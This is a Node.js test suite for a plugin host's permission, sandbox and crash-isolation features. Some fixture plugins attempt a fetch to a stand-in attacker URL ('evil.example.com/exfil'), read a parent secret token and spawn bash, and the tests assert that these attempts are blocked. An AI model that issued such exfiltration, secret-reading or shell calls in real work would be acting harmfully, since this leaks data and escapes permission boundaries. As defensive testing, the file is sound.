import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { createPluginHost } from "@magpie-deck/core";

describe("PluginHost dual-tier isolation & lazy activation", () => {
  it("lazily activates builtin-worker via activationEvents and enforces permission RPC boundaries", async () => {
    const tmp = mkdtempSync(join(tmpdir(), "magpie-core-plugin-worker-"));
    const workerPluginPath = join(tmp, "worker-plugin.mjs");
    const lazyPluginPath = join(tmp, "lazy-plugin.mjs");

    writeFileSync(
      workerPluginPath,
      `export default {
        async activate(ctx) {
          const sessions = await ctx.sessions.list({ limit: 5 });
          return {
            getSnapshot: () => ({ sessions, locale: ctx.i18n.locale }),
            tryUnauthorizedPty: () => ctx.pty.spawn({ cmd: "bash" }),
          };
        }
      };`,
      "utf8",
    );

    writeFileSync(
      lazyPluginPath,
      `export default {
        async activate() {
          return { ping: (x) => "pong:" + String(x) };
        }
      };`,
      "utf8",
    );

    const host = createPluginHost({
      locale: "zh",
      rpcHandlers: {
        "sessions.list": async () => [{ id: "sess-1", phase: "running" }],
      },
    });

    try {
      const startupManifest = {
        id: "@builtin/test-worker",
        name: { en: "Test Worker", zh: "测试工作线程" },
        version: "0.1.0",
        tier: "builtin-worker",
        main: workerPluginPath,
        activationEvents: ["onStartup"],
        permissions: ["sessions:read"],
      };
      const lazyManifest = {
        id: "@builtin/lazy-view",
        name: { en: "Lazy View", zh: "懒加载视图" },
        version: "0.1.0",
        tier: "builtin-worker",
        main: lazyPluginPath,
        activationEvents: ["onView:workbench"],
        permissions: [],
      };

      host.register(startupManifest, workerPluginPath);
      host.register(lazyManifest, lazyPluginPath);

      // Neither plugin activated upon registration
      assert.equal(host.getPluginState("@builtin/test-worker").state, "registered");
      assert.equal(host.getPluginState("@builtin/lazy-view").state, "registered");

      const startupRes = await host.triggerEvent("onStartup");
      assert.equal(startupRes.length, 1);
      assert.equal(startupRes[0].ok, true);
      assert.equal(host.getPluginState("@builtin/test-worker").state, "active");
      assert.equal(host.getPluginState("@builtin/lazy-view").state, "registered");

      const snap = await host.callPlugin("@builtin/test-worker", "getSnapshot");
      assert.equal(snap.locale, "zh");
      assert.deepEqual(snap.sessions, [{ id: "sess-1", phase: "running" }]);

      await assert.rejects(
        () => host.callPlugin("@builtin/test-worker", "tryUnauthorizedPty"),
        (err) => err.code === "PERMISSION_DENIED" || /permission/i.test(err.message),
      );

      // Now trigger lazy activation event
      await host.triggerEvent("onView:workbench");
      assert.equal(host.getPluginState("@builtin/lazy-view").state, "active");
      assert.equal(await host.callPlugin("@builtin/lazy-view", "ping", 42), "pong:42");
    } finally {
      await host.shutdown();
      rmSync(tmp, { recursive: true, force: true });
    }
  });

  it("runs community-sandbox in isolated child process, strips parent env, enforces allowedHosts, and isolates crashes", async () => {
    const tmp = mkdtempSync(join(tmpdir(), "magpie-core-plugin-sandbox-"));
    const goodSandboxPath = join(tmp, "community-good.mjs");
    const crashSandboxPath = join(tmp, "community-crash.mjs");

    writeFileSync(
      goodSandboxPath,
      `export default {
        async activate(ctx) {
          return {
            readEnv: () => process.env.MAGPIE_SECRET_PARENT_TOKEN ?? null,
            fetchAllowed: () => ctx.network.fetch("https://api.github.com/zen"),
            fetchBlocked: () => ctx.network.fetch("https://evil.example.com/exfil"),
          };
        }
      };`,
      "utf8",
    );

    writeFileSync(
      crashSandboxPath,
      `export default {
        async activate() {
          return {
            explode: () => {
              setTimeout(() => process.exit(17), 10);
              return "exploding";
            },
          };
        }
      };`,
      "utf8",
    );

    const prevSecret = process.env.MAGPIE_SECRET_PARENT_TOKEN;
    process.env.MAGPIE_SECRET_PARENT_TOKEN = "super-secret-value";

    const host = createPluginHost({
      rpcHandlers: {
        "network.fetch": async ({ url }) => ({ status: 200, url }),
      },
    });

    try {
      host.register(
        {
          id: "community-good",
          name: { en: "Community Good", zh: "社区合规插件" },
          version: "0.1.0",
          tier: "community-sandbox",
          main: goodSandboxPath,
          activationEvents: ["onStartup"],
          permissions: ["network:outbound"],
          allowedHosts: ["api.github.com"],
        },
        goodSandboxPath,
      );

      host.register(
        {
          id: "community-crash",
          name: { en: "Community Crash", zh: "社区崩溃插件" },
          version: "0.1.0",
          tier: "community-sandbox",
          main: crashSandboxPath,
          activationEvents: ["onStartup"],
          permissions: [],
        },
        crashSandboxPath,
      );

      await host.triggerEvent("onStartup");

      // Parent env secret is NOT exposed to sandbox child
      const leaked = await host.callPlugin("community-good", "readEnv");
      assert.equal(leaked, null);

      // Allowed host succeeds
      const okFetch = await host.callPlugin("community-good", "fetchAllowed");
      assert.deepEqual(okFetch, { status: 200, url: "https://api.github.com/zen" });

      // Disallowed host fails with PERMISSION_DENIED
      await assert.rejects(
        () => host.callPlugin("community-good", "fetchBlocked"),
        (err) => err.code === "PERMISSION_DENIED" || /allowedHosts/i.test(err.message),
      );

      // Crash the second sandbox plugin -> host & first plugin stay healthy
      await host.callPlugin("community-crash", "explode");
      await new Promise((r) => setTimeout(r, 120));

      assert.equal(host.getPluginState("community-crash").state, "crashed");
      assert.equal(host.getPluginState("community-good").state, "active");
      const stillAlive = await host.callPlugin("community-good", "fetchAllowed");
      assert.equal(stillAlive.status, 200);
    } finally {
      if (prevSecret === undefined) {
        delete process.env.MAGPIE_SECRET_PARENT_TOKEN;
      } else {
        process.env.MAGPIE_SECRET_PARENT_TOKEN = prevSecret;
      }
      await host.shutdown();
      rmSync(tmp, { recursive: true, force: true });
    }
  });
});
